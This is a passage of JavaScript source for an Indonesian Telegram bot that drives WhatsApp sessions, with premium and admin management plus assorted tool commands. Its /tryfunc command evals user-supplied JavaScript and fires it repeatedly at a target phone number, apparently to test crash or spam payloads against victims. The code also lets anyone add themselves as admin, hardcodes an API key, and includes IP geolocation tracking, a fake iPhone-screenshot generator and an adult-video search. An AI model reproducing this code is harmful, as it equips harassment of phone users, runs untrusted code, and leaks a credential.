    bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat menghubungkan ke WhatsApp. Silakan coba lagi."
    );
  }
});

bot.onText(/\/setcd (\d+[smh])/, (msg, match) => { 
const chatId = msg.chat.id; 
const response = setCooldown(match[1]);

bot.sendMessage(chatId, response); });

const moment = require('moment');

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/addprem(?:\s(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
      return bot.sendMessage(chatId, "❌ You are not authorized to add premium users.");
  }

  if (!match[1]) {
      return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID and duration. Example: /addprem 6843967527 30d.");
  }

  const args = match[1].split(' ');
  if (args.length < 2) {
      return bot.sendMessage(chatId, "❌ Missing input. Please specify a duration. Example: /addprem 6843967527 30d.");
  }

  const userId = parseInt(args[0].replace(/[^0-9]/g, ''));
  const duration = args[1];
  
  if (!/^\d+$/.test(userId)) {
      return bot.sendMessage(chatId, "❌ Invalid input. User ID must be a number. Example: /addprem 6843967527 30d.");
  }
  
  if (!/^\d+[dhm]$/.test(duration)) {
      return bot.sendMessage(chatId, "❌ Invalid duration format. Use numbers followed by d (days), h (hours), or m (minutes). Example: 30d.");
  }

  const now = moment();
  const expirationDate = moment().add(parseInt(duration), duration.slice(-1) === 'd' ? 'days' : duration.slice(-1) === 'h' ? 'hours' : 'minutes');

  if (!premiumUsers.find(user => user.id === userId)) {
      premiumUsers.push({ id: userId, expiresAt: expirationDate.toISOString() });
      savePremiumUsers();
      console.log(`${senderId} added ${userId} to premium until ${expirationDate.format('YYYY-MM-DD HH:mm:ss')}`);
      bot.sendMessage(chatId, `✅ User ${userId} has been added to the premium list until ${expirationDate.format('YYYY-MM-DD HH:mm:ss')}.`);
  } else {
      const existingUser = premiumUsers.find(user => user.id === userId);
      existingUser.expiresAt = expirationDate.toISOString(); // Extend expiration
      savePremiumUsers();
      bot.sendMessage(chatId, `✅ User ${userId} is already a premium user. Expiration extended until ${expirationDate.format('YYYY-MM-DD HH:mm:ss')}.`);
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/listprem/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
    return bot.sendMessage(chatId, "❌ You are not authorized to view the premium list.");
  }

  if (premiumUsers.length === 0) {
    return bot.sendMessage(chatId, "📌 No premium users found.");
  }

  let message = "```ＬＩＳＴ ＰＲＥＭＩＵＭ\n\n```";
  premiumUsers.forEach((user, index) => {
    const expiresAt = moment(user.expiresAt).format('YYYY-MM-DD HH:mm:ss');
    message += `${index + 1}. ID: \`${user.id}\`\n   Expiration: ${expiresAt}\n\n`;
  });

  bot.sendMessage(chatId, message, { parse_mode: "Markdown" });
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/addadmin(?:\s(.+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id

    if (!match || !match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /addadmin 6843967527.");
    }

    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. Example: /addadmin 6843967527.");
    }

    if (!adminUsers.includes(userId)) {
        adminUsers.push(userId);
        saveAdminUsers();
        console.log(`${senderId} Added ${userId} To Admin`);
        bot.sendMessage(chatId, `✅ User ${userId} has been added as an admin.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is already an admin.`);
    }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/delprem(?:\s(\d+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;

    // Cek apakah pengguna adalah owner atau admin
    if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
        return bot.sendMessage(chatId, "❌ You are not authorized to remove premium users.");
    }

    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Please provide a user ID. Example: /delprem 6843967527");
    }

    const userId = parseInt(match[1]);

    if (isNaN(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. User ID must be a number.");
    }

    // Cari index user dalam daftar premium
    const index = premiumUsers.findIndex(user => user.id === userId);
    if (index === -1) {
        return bot.sendMessage(chatId, `❌ User ${userId} is not in the premium list.`);
    }

    // Hapus user dari daftar
    premiumUsers.splice(index, 1);
    savePremiumUsers();
    bot.sendMessage(chatId, `✅ User ${userId} has been removed from the premium list.`);
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/deladmin(?:\s(\d+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;

    // Cek apakah pengguna memiliki izin (hanya pemilik yang bisa menjalankan perintah ini)
    if (!isOwner(senderId)) {
        return bot.sendMessage(
            chatId,
            "⚠️ *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
            { parse_mode: "Markdown" }
        );
    }

    // Pengecekan input dari pengguna
    if (!match || !match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /deladmin 6843967527.");
    }

    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. Example: /deladmin 6843967527.");
    }

    // Cari dan hapus user dari adminUsers
    const adminIndex = adminUsers.indexOf(userId);
    if (adminIndex !== -1) {
        adminUsers.splice(adminIndex, 1);
        saveAdminUsers();
        console.log(`${senderId} Removed ${userId} From Admin`);
        bot.sendMessage(chatId, `✅ User ${userId} has been removed from admin.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is not an admin.`);
    }
});

// ========= \ 𝘊𝘈𝘚𝘌 - 𝘚𝘗𝘌𝘚𝘐𝘈𝘓𝘐𝘚 / =========\\

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/tryfunc (\d+),(\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id;
  const targetNumber = match[1];
  const loopCount = parseInt(match[2]);
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;

  // ✅ try utama dibuka
  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "Tidak Ada Sender WhatsApp yang terhubung 🪧 ☇ Format: /addsender 628xx");
    }

    if (!msg.reply_to_message) {
      return bot.sendMessage(chatId, "❌ Reply pesan ini ke file JavaScript atau kode function yang ingin di-test!");
    }

    const repliedMsg = msg.reply_to_message;

    try {
      let testFunction;

      if (repliedMsg.document && repliedMsg.document.file_name.endsWith('.js')) {
        const fileLink = await bot.getFileLink(repliedMsg.document.file_id);
        const response = await fetch(fileLink);
        const fileContent = await response.text();

        const funcMatch = fileContent.match(/async\s+function\s+(\w+)\s*\([^)]*\)\s*{[\s\S]*?}/);
        if (!funcMatch) {
          return bot.sendMessage(chatId, "❌ File JavaScript tidak mengandung async function yang valid!");
        }

        eval(fileContent);
        testFunction = eval(funcMatch[1]);
      } else if (repliedMsg.text) {
        const funcMatch = repliedMsg.text.match(/async\s+function\s+(\w+)\s*\([^)]*\)\s*{[\s\S]*?}/);
        if (!funcMatch) {
          return bot.sendMessage(chatId, "❌ Kode tidak mengandung async function yang valid!");
        }

        eval(repliedMsg.text);
        testFunction = eval(funcMatch[1]);
      } else {
        return bot.sendMessage(chatId, "❌ Format tidak didukung! Kirim file .js atau kode function.");
      }

      if (typeof testFunction !== 'function') {
        return bot.sendMessage(chatId, "❌ Gagal memuat function!");
      }

      const progressMsg = await bot.sendMessage(chatId, `🔄 Memulai test function...\nTarget: ${formattedNumber}\nLoop: ${loopCount}x\nStatus: Processing...`);

      let successCount = 0;
      let errorCount = 0;
      const errors = [];

      for (let i = 0; i < loopCount; i++) {
        try {
          await testFunction(sock, target);
          await sleep(1000);
          successCount++;

          if (i % Math.ceil(loopCount / 10) === 0) {
            const progress = Math.round((i / loopCount) * 100);
            await bot.editMessageText(`🔄 Testing function...\nTarget: ${formattedNumber}\nLoop: ${i + 1}/${loopCount}\nProgress: █${'█'.repeat(progress / 10)}${'░'.repeat(10 - progress / 10)} ${progress}%\n✅ Success: ${successCount}\n❌ Error: ${errorCount}`, {
              chat_id: chatId,
              message_id: progressMsg.message_id
            });
          }

          await sleep(1500);
        } catch (err) {
          errorCount++;
          errors.push(`Loop ${i + 1}: ${err.message}`);
          console.error(`Error di loop ${i + 1}:`, err);
        }
      }

      let resultText = `📊 **TEST RESULTS**\n\n`;
      resultText += `🎯 Target: ${formattedNumber}\n`;
      resultText += `🔄 Total Loop: ${loopCount}x\n`;
      resultText += `✅ Success: ${successCount}\n`;
      resultText += `❌ Error: ${errorCount}\n`;
      resultText += `📈 Success Rate: ${((successCount / loopCount) * 100).toFixed(2)}%\n\n`;

      if (errors.length > 0) {
        resultText += `🚨 **ERROR DETAILS:**\n`;
        resultText += errors.slice(0, 5).join('\n');
        if (errors.length > 5) {
          resultText += `\n... dan ${errors.length - 5} error lainnya`;
        }
      }

      await bot.editMessageText(resultText, {
        chat_id: chatId,
        message_id: progressMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "Cek. ⚠︎", url: `wa.me/${formattedNumber}` }]
          ]
        }
      });
    } catch (error) {
      bot.sendMessage(chatId, `❌ Error saat testing: ${error.message}`);
    }

  // ✅ ini penutup try utama
  } catch (e) {
    console.error("Error utama:", e);
    bot.sendMessage(chatId, `❌ Terjadi kesalahan utama: ${e.message}`);
  }
});

// ========= \ 𝘊𝘈𝘚𝘌 - 𝘛𝘖𝘖𝘓𝘚 / =========\\
const iqcSessions = {};
bot.onText(/^\/ssip(.*)/, async (msg, match) => {
  const chatId = msg.chat.id;
  try {
    const args = msg.text.split(" ").slice(1);
    if (args.length < 3) {
      return bot.sendMessage(
        chatId,
        "❌ Format : `/ssiphone 12:00 100 Your Message`",
        { parse_mode: "Markdown" }
      );
    }

    const time = args[0];
    const battery = args[1];
    const message = args.slice(2).join(" ");

    iqcSessions[chatId] = { time, battery, message };

    await bot.sendMessage(chatId, "Pilih Provider favorite kamu", {
      reply_markup: {
        inline_keyboard: [
          [
            { text: "Axis", callback_data: "iqc_provider_Axis" },
            { text: "Telkomsel", callback_data: "iqc_provider_Telkomsel" }
          ],
          [
            { text: "Indosat", callback_data: "iqc_provider_Indosat" },
            { text: "IM3", callback_data: "iqc_provider_IM3" }
          ]
        ]
      }
    });
  } catch (err) {
    console.error("Failed /iqc:", err.message);
    bot.sendMessage(chatId, "Terjadi kesalahan saat memproses IQC.");
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  try {
    if (!query.data.startsWith("iqc_provider_")) return;

    const provider = query.data.replace("iqc_provider_", "");
    const data = iqcSessions[chatId];

    if (!data) {
      return bot.sendMessage(chatId, "Data IQC tidak ditemukan. Jalankan command /iqc lagi.");
    }

    const { time, battery, message } = data;
    await bot.answerCallbackQuery(query.id, { text: "Diproses..." });
    await bot.sendMessage(chatId, "Sedang membuat gambar...");

    const apiUrl = `https://joocode.zone.id/api/iqc?t=${encodeURIComponent(
      time
    )}&b=${encodeURIComponent(battery)}&m=${encodeURIComponent(
      message
    )}&p=${encodeURIComponent(provider)}`;

    await bot.sendPhoto(chatId, apiUrl, {
      caption: "✅ SsIphone By Fluxxo Created ★",
      parse_mode: "Markdown"
    });
  } catch (err) {
    console.error("ERROR callback_query:", err.message);
    bot.sendMessage(chatId, "Gagal generate IQC.");
  }
});

// ========= \ DARK - PEMBATAS / =========\\
async function trackIP(msg, args) {
    const chatId = msg.chat.id;

    if (args.length < 1) {
        const message = `Contoh: \`/trackip <ip address>\`\n/trackip 1.1.1.1`;
        bot.sendMessage(chatId, message, { parse_mode: 'Markdown' }); 
        sigma();
        return;
    }

    const [target] = args;

    if (target === '0.0.0.0') {
        bot.sendMessage(chatId, 'Jangan Di Ulangi Manis Nanti Di Delete User Mu');
        sigma();
        return;
    }

    try {
        const apiKey = '8fd0a436e74f44a7a3f94edcdd71c696'; 
        const response = await fetch(`https://api.ipgeolocation.io/ipgeo?apiKey=${apiKey}&ip=${target}`);
        const res = await fetch(`https://ipwho.is/${target}`);

        if (!response.ok || !res.ok) {
            throw new Error(`Gagal mengambil data IP. Status: ${response.status} or ${res.status}`);
        }

        const additionalInfo = await res.json();
        const ipInfo = await response.json();

        
        if (!ipInfo || typeof ipInfo !== 'object' || Object.keys(ipInfo).length === 0) {
             throw new Error('Data dari api.ipgeolocation.io tidak valid.');
        }
        if (!additionalInfo || typeof additionalInfo !== 'object' || Object.keys(additionalInfo).length === 0) {
            throw new Error('Data dari ipwho.is tidak valid');
        }

        const message = `Informasi IP untuk ${target}:\n` +
            `- Flags: ${ipInfo.country_flag || 'N/A'}\n` + 
           `- Country: ${ipInfo.country_name || 'N/A'}\n` +
            `- Capital: ${ipInfo.country_capital || 'N/A'}\n` +
            `- City: ${ipInfo.city || 'N/A'}\n` +
           `- ISP: ${ipInfo.isp || 'N/A'}\n` +
            `- Organization: ${ipInfo.organization || 'N/A'}\n` +
            `- Latitude: ${ipInfo.latitude || 'N/A'}\n` +
            `- Longitude: ${ipInfo.longitude || 'N/A'}\n\n` +
            `Google Maps: https://www.google.com/maps/place/${additionalInfo.latitude || ''}+${additionalInfo.longitude || ''}`;


        bot.sendMessage(chatId, message);
        
    } catch (error) {
        console.error(`Error melacak ${target}:`, error);
        bot.sendMessage(chatId, `Error melacak ${target}.  Silakan coba lagi nanti.  Error: ${error.message}`);  
        sigma();
    }
}

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/trackip (.+)/, (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
    const senderId = msg.from.id;
    const randomImage = getRandomImage();
if (shouldIgnoreMessage(msg)) return; ;
    const args = match[1].split(' ');

    trackIP(msg, args);
    bot.sendMessage(chatId, 'Bot siap digunakan.  Ketik /trackip <ip address> untuk melacak IP.');
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/^\/pinsearch(?:\s+(.+))?$/, async (msg, match) => {
  const chatId = msg.chat.id;
  const query = match[1];

  if (!query) {
    return bot.sendMessage(chatId, "❌ Format salah!\nContoh:\n`/pin anime`", {
      parse_mode: "Markdown",
      reply_to_message_id: msg.message_id
    });
  }

  const url = `https://api.nekolabs.my.id/discovery/pinterest/search?q=${encodeURIComponent(query)}`;
  let wait;

  try {
    await bot.sendChatAction(chatId, "upload_photo");
    wait = await bot.sendMessage(chatId, "🔎", {
      reply_to_message_id: msg.message_id
    });

    const res = await fetch(url);
    if (!res.ok) throw new Error(`HTTP ${res.status}`);

    const data = await res.json();
    if (!data.success || !Array.isArray(data.result) || data.result.length === 0)
      throw new Error("Tidak ditemukan hasil.");

    const results = data.result.slice(0, 5);
    const index = 0;
    const item = results[index];

    const caption = item.caption || "(tidak ada deskripsi)";
    const author = item.author?.fullname || "Anonim";
    const followers = item.author?.followers ?? 0;
    const pinUrl = item.url || "https://www.pinterest.com";

    const inlineKeyboard = {
      inline_keyboard: [
        [
          { text: "<<", callback_data: `pin_prev|${chatId}|${index}` },
          { text: `${index + 1}/${results.length}`, callback_data: "noop" },
          { text: ">>", callback_data: `pin_next|${chatId}|${index}` }
        ]
      ]
    };

    const sent = await bot.sendPhoto(chatId, item.imageUrl, {
      parse_mode: "Markdown",
      reply_markup: inlineKeyboard,
      reply_to_message_id: msg.message_id
    });

    await bot.deleteMessage(chatId, wait.message_id);

    // Simpan data hasil pencarian ke memori sementara
    global.pinData = global.pinData || {};
    global.pinData[sent.message_id] = { results, index };

  } catch (err) {
    console.error("❌ Error Pinterest:", err.message);
    const errMsg =
      err.message.includes("Tidak ditemukan")
        ? "❌ Tidak ada hasil ditemukan untuk pencarian itu."
        : err.message.includes("fetch")
        ? "🌐 Tidak bisa terhubung ke server Pinterest."
        : "⚠️ Terjadi kesalahan, coba lagi nanti.";

    if (wait) {
      try {
        await bot.editMessageText(errMsg, {
          chat_id: chatId,
          message_id: wait.message_id
        });
      } catch {
        await bot.sendMessage(chatId, errMsg, {
          reply_to_message_id: msg.message_id
        });
      }
    } else {
      await bot.sendMessage(chatId, errMsg, {
        reply_to_message_id: msg.message_id
      });
    }
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.on("callback_query", async (q) => {
  try {
    if (!q.data.startsWith("pin_")) return;

    const [action, chatId, idxStr] = q.data.split("|");
    const messageId = q.message.message_id;

    const data = global.pinData?.[messageId];
    if (!data) return bot.answerCallbackQuery(q.id, { text: "⚠️ Data sudah kadaluarsa." });

    let index = parseInt(idxStr);
    if (action === "pin_next") index = (index + 1) % data.results.length;
    if (action === "pin_prev") index = (index - 1 + data.results.length) % data.results.length;

    const item = data.results[index];
    const caption = item.caption || "(tidak ada deskripsi)";
    const author = item.author?.fullname || "Anonim";
    const followers = item.author?.followers ?? 0;
    const pinUrl = item.url || "https://www.pinterest.com";

    const inlineKeyboard = {
      inline_keyboard: [
        [
          { text: "<<", callback_data: `pin_prev|${chatId}|${index}` },
          { text: `${index + 1}/${data.results.length}`, callback_data: "noop" },
          { text: ">>", callback_data: `pin_next|${chatId}|${index}` }
        ]
      ]
    };

    await bot.editMessageMedia(
      {
        type: "photo",
        media: item.imageUrl,
        parse_mode: "Markdown"
      },
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: inlineKeyboard
      }
    );

    data.index = index;
    bot.answerCallbackQuery(q.id);
  } catch (err) {
    console.error("❌ Callback Error:", err.message);
    bot.answerCallbackQuery(q.id, { text: "⚠️ Gagal memuat gambar." });
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/\/getcode (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const randomImage = getRandomImage();
  const userId = msg.from.id;

  const url = (match[1] || "").trim();
  if (!/^https?:\/\//i.test(url)) {
    return bot.sendMessage(chatId, "example: /getcode https://namaweb");
  }

  try {
    const response = await axios.get(url, {
      responseType: "text",
      headers: { "User-Agent": "Mozilla/5.0 (compatible; Bot/1.0)" },
      timeout: 20000
    });
    const htmlContent = response.data;

    const filePath = path.join(__dirname, "web_source.html");
    fs.writeFileSync(filePath, htmlContent, "utf-8");

    await bot.sendDocument(chatId, filePath, {
      caption: `✅ CODE DARI ${url}`
    });

    fs.unlinkSync(filePath);
  } catch (err) {
    console.error(err);
    bot.sendMessage(chatId, "ERROR SAAT MENGAMBIL CODE WEB");
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/^\/xnxx(?: (.+))?$/, async (msg, match) => {
  const chatId = msg.chat.id;
  const query = match[1];

  if (!query) {
    return bot.sendMessage(chatId, '🔍 Contoh penggunaan:\n/xnxx jepang');
  }

  try {
    const res = await axios.get('https://www.ikyiizyy.my.id/search/xnxx', {
      params: {
        apikey: 'new',
        q: query
      }
    });

    const results = res.data.result;

    if (!results || results.length === 0) {
      return bot.sendMessage(chatId, `❌ Tidak ditemukan hasil untuk: *${query}*`, { parse_mode: 'Markdown' });
    }

    const text = results.slice(0, 3).map((v, i) => (
      `📹 *${v.title}*\n🕒 Durasi: ${v.duration}\n🔗 [Tonton Sekarang](${v.link})`
    )).join('\n\n');

    bot.sendMessage(chatId, `🔞 Hasil untuk: *${query}*\n\n${text}`, {
      parse_mode: 'Markdown',
      disable_web_page_preview: true
    });

  } catch (e) {
    console.error(e);
    bot.sendMessage(chatId, '❌ Terjadi kesalahan saat mengambil data.');
  }
});

// ========= \ DARK - PEMBATAS / =========\\
bot.onText(/^\/ssweb (.+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    const text = match[1];

    if (!text || !text.trim()) {
        return bot.sendMessage(chatId, "Contoh:\n/ssweb google.com");
    }

    try {
        bot.sendChatAction(chatId, "upload_photo").catch(() => {});

        let cleanUrl = text.replace(/^https?:\/\//, "").trim();
        let finalUrl = "https://" + cleanUrl;

        let ssImage = "https://image.thum.io/get/width/1900/crop/1000/fullpage/" + finalUrl;

        await bot.sendPhoto(chatId, ssImage, {
            caption: "_berhasil ssweb_",
            parse_mode: "Markdown"
        });

    } catch (e) {
        console.log("SSWEB ERROR:", e);
        bot.sendMessage(chatId, "⚠️ Server SS Web sedang offline atau URL tidak valid.");
    }
});

bot.onText(/^\/spotify (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const query = match[1];

  let wait;
  try {
    // Pesan tunggu
    wait = await bot.sendMessage(chatId, "⏳", {
      reply_to_message_id: msg.message_id
    });

    // Fetch dari API
    const apiUrl = `https://api.nekolabs.my.id/downloader/spotify/play/v1?q=${encodeURIComponent(query)}`;
    const res = await fetch(apiUrl);
    const data = await res.json();

    if (!data.success || !data.result?.downloadUrl) {
      return bot.editMessageText("❌ Lagu tidak ditemukan atau link tidak valid!", {
        chat_id: chatId,
        message_id: wait.message_id
      });
    }

    const info = data.result.metadata;
    const audioUrl = data.result.downloadUrl;

    if (!audioUrl.startsWith("http")) {
      return bot.editMessageText("⚠️ URL audio tidak valid, coba judul lain!", {
        chat_id: chatId,
        message_id: wait.message_id
      });
    }

    // Buat folder download kalau belum ada
    const downloadDir = path.join(process.cwd(), "downloads");
    if (!fs.existsSync(downloadDir)) fs.mkdirSync(downloadDir);

    // Nama file
    const fileName = `${info.title.replace(/[\/\\:*?"<>|]/g, "_")}.mp3`;
    const filePath = path.join(downloadDir, fileName);

    // Download audio dan simpan ke file lokal
    const fileRes = await fetch(audioUrl);
    if (!fileRes.ok) throw new Error("Gagal mengunduh audio");
    const buffer = Buffer.from(await fileRes.arrayBuffer());
    fs.writeFileSync(filePath, buffer);

    // Kirim ke user
    await bot.sendAudio(chatId, fs.createReadStream(filePath), {
      title: info.title,
      performer: info.artist,
      thumb: info.cover,
      caption: `🎵 *${info.title}* - ${info.artist}\n🕒 ${info.duration}\n🔗 [Spotify Link](${info.url})`,
      parse_mode: "Markdown",
      reply_to_message_id: msg.message_id
    });

    // Hapus file setelah dikirim
    fs.unlinkSync(filePath);

    await bot.deleteMessage(chatId, wait.message_id);
  } catch (err) {
    console.error("Error Spotify:", err);
    const errMsg = err.message.includes("fetch")
      ? "🌐 Gagal terhubung ke server Spotify."
      : "⚠️ Terjadi kesalahan saat memutar lagu.";

    if (wait) {
      await bot.editMessageText(errMsg, {
        chat_id: chatId,
        message_id: wait.message_id
      });
    } else {
      await bot.sendMessage(chatId, errMsg, {
        reply_to_message_id: msg.message_id
      });
    }
  }
});
